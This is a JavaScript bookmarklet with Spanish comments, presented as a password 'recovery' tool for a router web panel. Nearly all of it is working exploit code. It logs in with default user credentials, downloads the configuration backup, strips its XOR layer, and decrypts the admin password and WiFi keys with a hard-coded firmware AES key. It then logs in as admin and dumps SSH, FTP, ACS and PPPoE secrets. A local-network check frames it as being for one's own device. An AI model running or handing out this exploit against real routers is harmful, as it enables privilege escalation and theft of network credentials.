javascript:(() => {
    const code = String.raw`
(async function() {
    // Firmware internacional (*_inter). Resuelven a:
    //   http://192.168.1.1/html/login_inter.html
    //   http://192.168.1.1/html/main_inter.html
    const LOGIN_PAGE = '/html/login_inter.html';

    // Credenciales de bajo privilegio (usuario normal). Son las de la etiqueta
    // del router o las que el ISP entrego al instalar el servicio.
    const BASIC_USER = 'user';
    const BASIC_PASS = 'user1234';
    // Si el login normal falla, pedir usuario/contrasena por ventana.
    // Ponlo en false para ejecucion no interactiva.
    const ASK_IF_BASIC_LOGIN_FAILS = true;

    // Backup de configuracion: se genera con la sesion del usuario normal y
    // se sirve en /cgi-bin/download?usrconfig_conf.
    const CONFIG_DL_PAGE = '/cgi-bin/download?usrconfig_conf';
    const CFG_XOR_K = 104;                  // XOR: byte ^ ((i + 104) & 0xFF); se autodetecta
    const CFG_AES_KEY = 'ABCDEFGHIJKLMNOP'; // clave AES-128-ECB que usa el firmware

    // Login de administrador. La contrasena se recupera del backup.
    // Se hace un solo intento: varios fallos pueden bloquear la cuenta 30 minutos.
    const ADMIN_USER = 'admin';

    function log(s) { console.log('[FH-Recovery] ' + s); }
    function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

    function getFrame() {
        let iframe = document.getElementById('fh_recovery_frame');
        if (!iframe) {
            iframe = document.createElement('iframe');
            iframe.id = 'fh_recovery_frame';
            iframe.style.cssText = 'position:fixed;left:-10000px;top:-10000px;width:1px;height:1px;opacity:0;';
            document.documentElement.appendChild(iframe);
        }
        return iframe;
    }

    function frameWindow(iframe) { return iframe.contentWindow; }
    function frameDocument(iframe) { return iframe.contentDocument || iframe.contentWindow.document; }
    function safeHref(win) { try { return String(win.location.href); } catch (e) { return '(cross-origin)'; } }

    async function loadFrame(url) {
        const iframe = getFrame();
        await new Promise(resolve => {
            iframe.onload = () => resolve();
            iframe.src = url;
        });
        await sleep(300);
        return iframe;
    }

    async function waitForLoginForm(iframe) {
        for (let i = 0; i < 50; i++) {
            const doc = frameDocument(iframe);
            if (doc && doc.getElementById('user_name') && doc.getElementById('loginpp')) return true;
            await sleep(200);
        }
        return false;
    }

    async function waitForNavigation(iframe, beforeHref) {
        for (let i = 0; i < 60; i++) {
            const href = safeHref(frameWindow(iframe));
            if (href && /^https?:/i.test(href) && href !== beforeHref && !/login/i.test(href)) return href;
            await sleep(250);
        }
        return null;
    }

    function isMainPage(href) { return /\/main[^\/]*\.html/i.test(href); }
    function isFirstLoginPage(href) { return /(modifypwd|default_pwd|fast_settings)/i.test(href); }

    // GET a /cgi-bin/ajax sin bloquearse en 403 y resolviendo con el status real.
    function apiGet(win, method, timeoutMs) {
        return new Promise(resolve => {
            var XHRCtor = (win && win.XMLHttpRequest) || window.XMLHttpRequest;
            var xhr;
            try { xhr = new XHRCtor(); } catch (e) { return resolve({ __error: String(e) }); }
            var done = false;
            var finish = function (v) { if (!done) { done = true; resolve(v); } };
            var timer = setTimeout(function () { try { xhr.abort(); } catch (e) {} finish({ __timeout: true }); }, timeoutMs || 5000);
            xhr.onreadystatechange = function () {
                if (xhr.readyState !== 4) return;
                clearTimeout(timer);
                var parsed = null;
                try { parsed = JSON.parse(xhr.responseText); } catch (e) {}
                if (parsed) return finish(parsed);
                finish({ __status: xhr.status, __body: String(xhr.responseText || '').slice(0, 200) });
            };
            var url = '/cgi-bin/ajax?ajaxmethod=' + encodeURIComponent(method) + '&_=' + Math.random();
            try { xhr.open('GET', url, true); xhr.send(null); }
            catch (e) { clearTimeout(timer); finish({ __error: String(e) }); }
        });
    }

    function installLoginInstrumentation(win) {
        if (!win.XHR || typeof win.XHR.post !== 'function' || win.XHR.__fhWrapped) return;
        var orig = win.XHR.post;
        win.XHR.post = function (method, data, cb) {
            return orig.call(this, method, data, function (resp) {
                if (method === 'do_login') win.__fhLoginResp = resp;
                if (typeof cb === 'function') { try { cb(resp); } catch (e) { console.error(e); } }
            });
        };
        win.XHR.__fhWrapped = true;
    }

    async function loginInFrame(user, pass) {
        var iframe = await loadFrame(LOGIN_PAGE);
        if (!await waitForLoginForm(iframe)) throw new Error('no cargo el formulario en ' + LOGIN_PAGE);

        var doc = frameDocument(iframe);
        var win = frameWindow(iframe);
        log('Login page: ' + safeHref(win) + ' | XHR=' + typeof win.XHR + ' | $post=' + typeof win.$post
            + ' | onlogin=' + typeof win.onlogin + ' | zkzcode=' + (typeof win.zkzcode === 'string' ? JSON.stringify(win.zkzcode) : typeof win.zkzcode));

        try {
            win.alert = function (m) { log('iframe alert: ' + m); };
            win.confirm = function () { return false; };
        } catch (e) {}

        doc.getElementById('user_name').value = user;
        doc.getElementById('loginpp').value = pass;

        try {
            if (typeof win.zkzcode === 'string' && win.zkzcode.length) {
                var vc = doc.getElementById('validate_code');
                if (vc) vc.value = win.zkzcode;
            }
        } catch (e) {}

        win.__fhLoginResp = undefined;
        installLoginInstrumentation(win);

        var before = safeHref(win);
        var loginFn = win.onlogin || win.onLogin;
        if (typeof loginFn === 'function') {
            loginFn.call(win, 1);
        } else {
            var btn = doc.getElementById('login_btn')
                   || doc.querySelector('button[onclick], input[type="submit"], button[type="submit"]');
            if (!btn) throw new Error('no encontre onlogin() ni boton de login');
            btn.click();
        }

        var nav = await waitForNavigation(iframe, before);
        if (!nav) {
            var hintEl = doc.getElementById('login_error_hint');
            var hint = hintEl ? String(hintEl.textContent || '').trim() : '';
            throw new Error('login NO navego (usuario ' + user + ')'
                + ' | do_login=' + JSON.stringify(win.__fhLoginResp)
                + ' | hint=' + JSON.stringify(hint)
                + ' | href=' + safeHref(win));
        }

        if (isFirstLoginPage(nav)) {
            log('Login OK, pero el firmware pide cambio de contrasena en ' + nav);
        } else if (isMainPage(nav)) {
            log('Login OK -> ' + nav);
        } else if (/\/index\.html/i.test(nav)) {
            throw new Error('login rechazado (redirigido a index.html); credenciales invalidas'
                + ' | do_login=' + JSON.stringify(win.__fhLoginResp));
        } else {
            throw new Error('login navego a pagina inesperada: ' + nav
                + ' | do_login=' + JSON.stringify(win.__fhLoginResp));
        }

        await sleep(600);
        return iframe;
    }

    async function tryLogin(user, pass) {
        try {
            var iframe = await loginInFrame(user, pass);
            return { ok: true, iframe: iframe, win: frameWindow(iframe) };
        } catch (e) {
            return { ok: false, error: String((e && e.message) || e) };
        }
    }

    function shortJson(o) {
        try { return JSON.stringify(o).slice(0, 700); } catch (e) { return String(o); }
    }

    // ----- Descifrado usando el propio fhdecrypt() del firmware -----
    // aes.js descarga "acs_random" (clave de sesión) y define fhdecrypt().
    async function ensureFhDecrypt(win) {
        if (typeof win.fhdecrypt === 'function') return win;
        try {
            var doc = win.document;
            var s = doc.createElement('script');
            s.src = '/js/aes.js?t=' + new Date().getTime();
            (doc.head || doc.documentElement).appendChild(s);
        } catch (e) {}
        for (var i = 0; i < 60; i++) {
            if (typeof win.fhdecrypt === 'function') return win;
            await sleep(200);
        }
        return win;
    }

    async function getDecryptFrame(idTag) {
        var id = 'fh_recovery_decrypt_frame' + (idTag ? '_' + idTag : '');
        var f = document.getElementById(id);
        if (!f) {
            f = document.createElement('iframe');
            f.id = id;
            f.style.cssText = 'position:fixed;left:-10000px;top:-10000px;width:1px;height:1px;opacity:0;';
            document.documentElement.appendChild(f);
            await new Promise(function (res) { f.onload = res; f.src = LOGIN_PAGE; });
            await sleep(500);
        }
        var w = f.contentWindow;
        for (var i = 0; i < 40; i++) {
            if (typeof w.fhdecrypt === 'function') return w;
            await sleep(200);
        }
        return w;
    }

    function tryFhDecrypt(win, hex) {
        try {
            var out = win.fhdecrypt(hex);
            if (typeof out !== 'string') return null;
            out = out.replace(/\0+$/, '');
            if (!out.length) return null;
            if (/[\x00-\x08\x0B\x0C\x0E-\x1F]/.test(out)) return null;
            return out;
        } catch (e) { return null; }
    }

    // POST autenticado usando el XHR del router (agrega ajaxmethod + sessionid).
    function xhrPost(win, method, data, timeoutMs) {
        return new Promise(function (resolve) {
            if (!win.XHR || typeof win.XHR.post !== 'function') return resolve({ __error: 'sin XHR.post' });
            var done = false;
            var timer = setTimeout(function () { if (!done) { done = true; resolve({ __timeout: true }); } }, timeoutMs || 10000);
            try {
                win.XHR.post(method, data, function (resp) {
                    if (done) return;
                    done = true; clearTimeout(timer); resolve(resp === undefined ? null : resp);
                });
            } catch (e) { clearTimeout(timer); resolve({ __error: String(e) }); }
        });
    }

    // ===== AES-128-ECB (para descifrar WebSuperPassword / KeyPassphrase del backup) =====
    var AES128 = (function () {
        var sbox = [
            0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
            0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
            0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
            0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
            0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
            0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
            0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
            0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
            0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
            0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
            0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
            0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
            0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
            0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
            0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
            0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
        ];
        var inv = new Array(256);
        for (var i = 0; i < 256; i++) inv[sbox[i]] = i;
        var rcon = [0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36];

        function mul(a, b) {
            var p = 0;
            for (var i = 0; i < 8; i++) {
                if (b & 1) p ^= a;
                var hi = a & 0x80;
                a = (a << 1) & 0xff;
                if (hi) a ^= 0x1b;
                b >>= 1;
            }
            return p & 0xff;
        }
        function expandKey(key) {
            var w = [];
            for (var i = 0; i < 4; i++) w.push(key.slice(4 * i, 4 * i + 4));
            for (var n = 4; n < 44; n++) {
                var t = w[n - 1].slice();
                if (n % 4 === 0) {
                    t = [sbox[t[1]], sbox[t[2]], sbox[t[3]], sbox[t[0]]];
                    t[0] ^= rcon[(n / 4) - 1];
                }
                var pv = w[n - 4];
                w.push([pv[0] ^ t[0], pv[1] ^ t[1], pv[2] ^ t[2], pv[3] ^ t[3]]);
            }
            return w;
        }
        function addRoundKey(s, w, round) {
            for (var c = 0; c < 4; c++) {
                var k = w[round * 4 + c];
                for (var r = 0; r < 4; r++) s[4 * c + r] ^= k[r];
            }
        }
        function invShiftRows(s) {
            var o = s.slice();
            for (var r = 1; r < 4; r++)
                for (var c = 0; c < 4; c++) s[4 * c + r] = o[4 * ((c - r + 4) % 4) + r];
        }
        function invSubBytes(s) { for (var i = 0; i < 16; i++) s[i] = inv[s[i]]; }
        function invMixColumns(s) {
            for (var c = 0; c < 4; c++) {
                var a0 = s[4 * c], a1 = s[4 * c + 1], a2 = s[4 * c + 2], a3 = s[4 * c + 3];
                s[4 * c]     = mul(a0, 14) ^ mul(a1, 11) ^ mul(a2, 13) ^ mul(a3, 9);
                s[4 * c + 1] = mul(a0, 9)  ^ mul(a1, 14) ^ mul(a2, 11) ^ mul(a3, 13);
                s[4 * c + 2] = mul(a0, 13) ^ mul(a1, 9)  ^ mul(a2, 14) ^ mul(a3, 11);
                s[4 * c + 3] = mul(a0, 11) ^ mul(a1, 13) ^ mul(a2, 9)  ^ mul(a3, 14);
            }
        }
        function decryptBlock(block, w) {
            var s = block.slice();
            addRoundKey(s, w, 10);
            for (var round = 9; round >= 1; round--) {
                invShiftRows(s); invSubBytes(s); addRoundKey(s, w, round); invMixColumns(s);
            }
            invShiftRows(s); invSubBytes(s); addRoundKey(s, w, 0);
            return s;
        }
        function keyBytes(str) {
            var out = [];
            for (var i = 0; i < 16; i++) out.push(i < str.length ? str.charCodeAt(i) & 0xff : 0);
            return out;
        }
        return {
            decryptHex: function (hex, keyStr) {
                hex = String(hex || '').replace(/[^0-9a-fA-F]/g, '');
                if (!hex.length || hex.length % 32 !== 0) return null;
                var w = expandKey(keyBytes(keyStr || CFG_AES_KEY));
                var bytes = [];
                for (var i = 0; i < hex.length; i += 2) bytes.push(parseInt(hex.substr(i, 2), 16));
                var out = [];
                for (var b = 0; b < bytes.length; b += 16) {
                    var d = decryptBlock(bytes.slice(b, b + 16), w);
                    for (var j = 0; j < 16; j++) out.push(d[j]);
                }
                var s = '';
                for (var k = 0; k < out.length; k++) s += String.fromCharCode(out[k]);
                return s.replace(/\0+$/, '');
            }
        };
    })();

    function xorCounter(bytes, k) {
        var out = new Uint8Array(bytes.length);
        for (var i = 0; i < bytes.length; i++) out[i] = bytes[i] ^ ((i + k) & 0xff);
        return out;
    }
    function bytesToStr(bytes) {
        var s = '', step = 8192;
        for (var i = 0; i < bytes.length; i += step) {
            s += String.fromCharCode.apply(null, bytes.subarray(i, Math.min(i + step, bytes.length)));
        }
        return s;
    }
    // El backup usa XOR con un contador que cambia entre firmwares. Probamos el
    // valor conocido primero y, si no aparece texto UCI, recorremos 0..255.
    function detectXorKey(bytes) {
        var order = [CFG_XOR_K];
        for (var k = 0; k < 256; k++) if (k !== CFG_XOR_K) order.push(k);
        var probeLen = Math.min(bytes.length, 4096);
        for (var i = 0; i < order.length; i++) {
            var key = order[i];
            var probe = new Uint8Array(probeLen);
            for (var j = 0; j < probeLen; j++) probe[j] = bytes[j] ^ ((j + key) & 0xff);
            if (bytesToStr(probe).indexOf('config interface') !== -1) return key;
        }
        return -1;
    }
    function xhrBinary(win, url, timeoutMs) {
        return new Promise(function (resolve) {
            var XH = (win && win.XMLHttpRequest) || window.XMLHttpRequest;
            var x; try { x = new XH(); } catch (e) { return resolve(null); }
            var done = false;
            var timer = setTimeout(function () { if (!done) { done = true; try { x.abort(); } catch (e) {} resolve(null); } }, timeoutMs || 20000);
            x.onreadystatechange = function () {
                if (x.readyState !== 4) return;
                clearTimeout(timer);
                if (done) return; done = true;
                if (x.status !== 200 || !x.response) return resolve(null);
                resolve(new Uint8Array(x.response));
            };
            try { x.open('GET', url, true); x.responseType = 'arraybuffer'; x.send(null); }
            catch (e) { clearTimeout(timer); resolve(null); }
        });
    }
    function cfgBlocks(txt) {
        var parts = ('\n' + txt).split(/\nconfig interface /);
        var out = [];
        for (var i = 1; i < parts.length; i++) {
            var raw = 'config interface ' + parts[i];
            var m = raw.match(/^config interface '([^']*)'/);
            if (m) out.push({ iface: m[1], raw: raw });
        }
        return out;
    }
    function cfgOpt(block, name) {
        var m = block.raw.match(new RegExp("option\\s+" + name + "\\s+'([^']*)'"));
        return m ? m[1] : null;
    }
    // Descarta valores vacios o con caracteres de control (clave AES distinta).
    function cleanSecret(s) {
        if (typeof s !== 'string') return null;
        s = s.replace(/\0+$/, '');
        if (!s.length) return null;
        if (/[\x00-\x08\x0B\x0C\x0E-\x1F]/.test(s)) return null;
        return s;
    }

    // Descarga el backup de config (down_cfgfile + /cgi-bin/download), lo descifra
    // (XOR i+104) y extrae/descifra (AES-128-ECB) la password admin y las claves WiFi.
    async function recoverFromConfig(win, recon) {
        try {
            log('Solicitando backup de configuracion...');
            var r = await xhrPost(win, 'down_cfgfile', {}, 15000);
            log('down_cfgfile resp: ' + shortJson(r));
            await sleep(1500);
            var bytes = null;
            for (var i = 0; i < 5 && !bytes; i++) {
                bytes = await xhrBinary(win, CONFIG_DL_PAGE, 20000);
                if (!bytes) await sleep(1500);
            }
            if (!bytes) {
                // Fallback: disparar down_cfgfile por GET con un sessionid fresco.
                try {
                    var sr = await apiGet(win, 'get_refresh_sessionid', 6000);
                    if (sr && sr.sessionid) {
                        log('Reintentando down_cfgfile por GET...');
                        await xhrBinary(win, '/cgi-bin/ajax?ajaxmethod=down_cfgfile&sessionid=' + encodeURIComponent(sr.sessionid) + '&_=' + Math.random(), 15000);
                        await sleep(2000);
                        bytes = await xhrBinary(win, CONFIG_DL_PAGE, 20000);
                    }
                } catch (e) {}
            }
            if (!bytes) { log('No pude descargar usrconfig_conf (sesion/permiso).'); return null; }
            log('Backup descargado: ' + bytes.length + ' bytes');

            var xorKey = detectXorKey(bytes);
            if (xorKey < 0) {
                log('No pude detectar el XOR del backup; el firmware puede usar otro formato.');
                return null;
            }
            var txt = bytesToStr(xorCounter(bytes, xorKey));
            if (txt.indexOf('config interface') === -1) {
                log('El backup no parece UCI tras XOR; aborto.');
                return null;
            }
            log('Backup descifrado (XOR i+' + xorKey + ').');

            var blocks = cfgBlocks(txt);
            var adminUser = null, adminPass = null, wifiMap = {};
            for (var j = 0; j < blocks.length; j++) {
                var b = blocks[j], iface = b.iface;
                if (iface.indexOf('X_FH_WebUserInfo') !== -1) {
                    var u = cfgOpt(b, 'WebSuperUsername'); if (u) adminUser = u;
                    var pHex = cfgOpt(b, 'WebSuperPassword');
                    if (pHex) adminPass = cleanSecret(AES128.decryptHex(pHex, CFG_AES_KEY));
                }
                var mm = iface.match(/WLANConfiguration__([0-9]+)__/);
                if (mm) {
                    var kp = cfgOpt(b, 'KeyPassphrase');
                    if (kp) { var kk = cleanSecret(AES128.decryptHex(kp, CFG_AES_KEY)); if (kk) wifiMap[mm[1]] = kk; }
                }
            }

            var wifis = [];
            var wo = recon && recon.get_allwan_info && recon.get_allwan_info.wifi_obj_enable;
            for (var n in wifiMap) wifis.push({ index: n, ssid: wo ? (wo['ssid' + n] || '') : '', key: wifiMap[n] });
            wifis.sort(function (a, c) { return (+a.index) - (+c.index); });

            if (!adminUser) adminUser = ADMIN_USER;
            if (adminPass) log('*** Admin recuperado del backup: ' + adminUser + ' / ' + adminPass + ' ***');
            else log('No encontre/descifre WebSuperPassword.');
            for (var w = 0; w < wifis.length; w++) {
                log('WiFi ' + wifis[w].index + (wifis[w].ssid ? (' (' + wifis[w].ssid + ')') : '') + ' = ' + wifis[w].key);
            }
            return { adminUser: adminUser, adminPass: adminPass, wifi: wifis, text: txt };
        } catch (e) {
            log('Error recuperando backup: ' + String((e && e.message) || e));
            return null;
        }
    }

    async function decryptReport(mainWin, data) {
        var dw = await ensureFhDecrypt(mainWin);
        if (typeof dw.fhdecrypt !== 'function') dw = await getDecryptFrame();
        log('Decryptor: fhdecrypt=' + typeof dw.fhdecrypt + ' | random_acs=' + typeof dw.random_acs + ' | acs_random=' + (typeof dw.acs_random));
        if (typeof dw.fhdecrypt !== 'function') { log('No hay fhdecrypt(); no puedo descifrar.'); return; }

        for (var i = 0; i < 60; i++) {
            if (typeof dw.acs_random === 'string' && dw.acs_random.length) break;
            await sleep(250);
        }
        if (typeof dw.random_acs === 'function') {
            try { log('random_acs() = ' + JSON.stringify(dw.random_acs())); } catch (e) {}
        }
        if (typeof dw.acs_random === 'string') log('acs_random len=' + dw.acs_random.length);
        else log('acs_random no disponible; fhdecrypt puede fallar.');

        var found = 0;
        function walk(o, path) {
            if (typeof o === 'string') {
                var isHex = /^[0-9A-Fa-f]{32,}$/.test(o) && o.length % 32 === 0;
                if (isHex && /(pass|pwd|user|secret|key|login)/i.test(path)) {
                    var d = tryFhDecrypt(dw, o);
                    if (d !== null) { log('  [dec] ' + path + ' = ' + d); found++; }
                    else { log('  [dec-fail] ' + path + ' (' + o.length + ' hex)'); }
                } else if (/(pass|pwd|user|secret|ssid|key|login|pin)/i.test(path)
                           && o.length > 0 && o.length <= 100
                           && !/^\d+$/.test(o) && !/^[0-9A-Fa-f]+$/.test(o)) {
                    // Valores en claro (PPPoE/WiFi/SSID, etc.)
                    log('  [raw] ' + path + ' = ' + o);
                }
                return;
            }
            if (Array.isArray(o)) { for (var j = 0; j < o.length; j++) walk(o[j], path + '[' + j + ']'); return; }
            if (o && typeof o === 'object') { for (var k in o) walk(o[k], path ? path + '.' + k : k); }
        }
        walk(data, '');
        if (!found) log('No se descifro ningun valor (clave distinta o valores no cifrados).');
    }

    // Reconocimiento read-only. En sesion normal muchas respuestas daran 403; en admin daran datos.
    async function interRecon(win) {
        var methods = [
            'get_base_info', 'get_operator', 'get_web_config', 'get_login_user',
            'get_super_userName', 'get_superadmin_userName', 'get_acs_random', 'get_device_name',
            'get_ssh_info', 'get_ftpservices', 'get_ftpclient_info', 'get_acs_info',
            'get_allwan_info_inter', 'get_allwan_info', 'get_allwan_info_broadBand', 'get_single_wan_info', 'get_pppoe_quick',
            'getWlanBasicSettings', 'getWlanBasicSettings_5G', 'getWlanBasicSettingsAll', 'getWlanBasicSettingsAll_5G',
            'get_router_info',
            'get_username', 'get_web_admin_config', 'get_web_port',
            'get_user_account_enable_info', 'get_wifi_user_list',
            'get_all_preconfig_info', 'get_preconfig', 'get_service_config_info',
            'get_web_log', 'get_config_flag', 'get_fiberweb_info'
        ];
        var out = {};
        for (var i = 0; i < methods.length; i++) {
            var m = methods[i];
            var r = await apiGet(win, m, 5000);
            out[m] = r;
            log('  ' + m + ' => ' + shortJson(r));
        }
        return out;
    }

    // ---------- Reconocimiento rapido (solo lectura) ----------
    async function quickRecon(win) {
        var methods = ['get_base_info', 'get_device_name', 'get_operator', 'get_super_userName', 'get_allwan_info'];
        var out = {};
        for (var i = 0; i < methods.length; i++) {
            var m = methods[i];
            var r = await apiGet(win, m, 5000);
            out[m] = r;
            log('  ' + m + ' => ' + shortJson(r));
        }
        return out;
    }

    // ---------- Panel flotante con el resultado ----------
    function showPanel(title, lines) {
        try {
            var old = document.getElementById('fh_recovery_panel');
            if (old && old.parentNode) old.parentNode.removeChild(old);
            var box = document.createElement('div');
            box.id = 'fh_recovery_panel';
            box.style.cssText = 'position:fixed;z-index:2147483647;top:16px;right:16px;width:390px;'
                + 'max-width:calc(100vw - 32px);max-height:80vh;overflow:auto;background:#101418;color:#e8eef5;'
                + 'font:13px/1.5 Consolas,monospace;padding:14px 16px;border:1px solid #2b3947;border-radius:10px;'
                + 'box-shadow:0 12px 40px rgba(0,0,0,.55);text-align:left;';
            var h = document.createElement('div');
            h.textContent = title;
            h.style.cssText = 'font-weight:700;font-size:15px;margin:0 0 10px;color:#7dff9b;';
            box.appendChild(h);
            for (var i = 0; i < lines.length; i++) {
                var row = document.createElement('div');
                row.textContent = lines[i];
                row.style.cssText = 'white-space:pre-wrap;word-break:break-word;margin:2px 0;';
                if (/^!/.test(lines[i])) row.style.color = '#ffb86b';
                box.appendChild(row);
            }
            var close = document.createElement('button');
            close.textContent = 'Cerrar';
            close.style.cssText = 'margin-top:12px;padding:6px 12px;cursor:pointer;background:#243244;'
                + 'color:#e8eef5;border:1px solid #3b4d63;border-radius:6px;';
            close.onclick = function () { if (box.parentNode) box.parentNode.removeChild(box); };
            box.appendChild(close);
            document.documentElement.appendChild(box);
        } catch (e) {
            alert(title + '\n' + lines.join('\n'));
        }
    }

    // Evita ejecuciones accidentales contra hosts publicos.
    function hostIsPrivate(h) {
        if (!h) return false;
        h = String(h).toLowerCase();
        if (h === 'localhost' || h === '::1' || h === '[::1]') return true;
        if (/^127\./.test(h)) return true;
        if (/^10\./.test(h)) return true;
        if (/^192\.168\./.test(h)) return true;
        if (/^172\.(1[6-9]|2[0-9]|3[01])\./.test(h)) return true;
        if (/\.local$/.test(h)) return true;
        return false;
    }

    async function loginUser() {
        var r = await tryLogin(BASIC_USER, BASIC_PASS);
        if (r.ok) return r;
        log('El login ' + BASIC_USER + '/' + BASIC_PASS + ' fallo: ' + r.error);
        if (!ASK_IF_BASIC_LOGIN_FAILS) return r;

        var u = window.prompt('Usuario de acceso al router (normalmente "user"):', BASIC_USER);
        if (u === null || u === '') return r;
        var p = window.prompt('Contrasena de acceso (la de la etiqueta del router):', '');
        if (p === null || p === '') return r;
        return await tryLogin(u, p);
    }

    try {
        if (!hostIsPrivate(location.hostname)) {
            alert('Este script solo debe ejecutarse desde la red local de tu propio router.');
            return;
        }

        log('Iniciando recuperacion en ' + location.href);
        var r0 = await loginUser();
        if (!r0.ok) {
            showPanel('No se pudo iniciar sesion', [
                'No pude entrar con el usuario normal.',
                'Prueba con las credenciales de la etiqueta del router y vuelve a ejecutar.',
                'Detalle: ' + r0.error
            ]);
            return;
        }
        var iframe = r0.iframe;
        var W = r0.win;
        log('Sesion de usuario normal OK.');

        // Recon minimo: modelo y SSIDs (los SSIDs se usan para etiquetar las claves WiFi).
        var userRecon = await quickRecon(W);
        window.__fhRecoveryReconUser = userRecon;
        var base = userRecon.get_base_info || {};
        if (base.ModelName && String(base.ModelName).toUpperCase().indexOf('HG6145F') === -1) {
            log('Aviso: el modelo reportado es ' + base.ModelName + ' (probado en HG6145F).');
        }

        log('== Recuperando credenciales desde el backup de configuracion ==');
        var cfg = await recoverFromConfig(W, userRecon);
        window.__fhRecoveryConfig = cfg;

        var resultLines = [];
        if (base.ModelName) resultLines.push('Modelo: ' + base.ModelName);
        if (cfg && cfg.wifi && cfg.wifi.length) {
            for (var wi = 0; wi < cfg.wifi.length; wi++) {
                var wv = cfg.wifi[wi];
                resultLines.push('WiFi ' + wv.index + (wv.ssid ? ' (' + wv.ssid + ')' : '') + ': ' + wv.key);
            }
        }
        if (!cfg || !cfg.adminPass) {
            resultLines.unshift('! No pude recuperar la contrasena de admin.');
            resultLines.push('Revisa que el login de usuario normal funcione y que el backup se descargue.');
            showPanel('Resultado parcial', resultLines);
            return;
        }

        log('== Probando login de administrador ==');
        var ra = await tryLogin(cfg.adminUser || ADMIN_USER, cfg.adminPass);
        if (!ra.ok) {
            resultLines.unshift('! Encontre la contrasena admin, pero el login fallo.');
            resultLines.push('Admin: ' + (cfg.adminUser || ADMIN_USER));
            resultLines.push('Contrasena: ' + cfg.adminPass);
            resultLines.push('Detalle: ' + ra.error);
            if (/bloque|3time|login_result[^0-9]*2/i.test(ra.error)) {
                resultLines.push('La cuenta puede estar bloqueada 30 min por intentos fallidos.');
            }
            showPanel('Resultado', resultLines);
            return;
        }

        W = ra.win;
        iframe = ra.iframe;
        log('*** LOGIN ADMIN OK ***');
        log('Usuario: ' + (cfg.adminUser || ADMIN_USER));
        log('Contrasena: ' + cfg.adminPass);

        resultLines.unshift('ADMIN: ' + (cfg.adminUser || ADMIN_USER) + ' / ' + cfg.adminPass);
        resultLines.push('');
        resultLines.push('Abre http://' + location.host + '/html/main_inter.html');
        resultLines.push('Entra como admin y cambia la contrasena.');
        resultLines.push('La consola (F12) tiene el detalle de SSH/FTP/ACS/PPPoE.');
        showPanel('Recuperacion completada', resultLines);

        // Recon completo con la sesion admin. Puede tardar; el panel ya muestra lo importante.
        try {
            var adminRecon = await interRecon(W);
            window.__fhRecoveryReconAdmin = adminRecon;
            await decryptReport(W, adminRecon);
        } catch (e) {
            log('No pude completar el recon de admin: ' + String((e && e.message) || e));
        }
    } catch (e) {
        console.error(e);
        showPanel('Error', [
            'Ocurrio un error: ' + String((e && e.message) || e),
            'Revisa la consola (F12) para mas detalles.'
        ]);
    }
})();
    `;
    document.documentElement.appendChild(document.createElement('script')).text = code;
})();
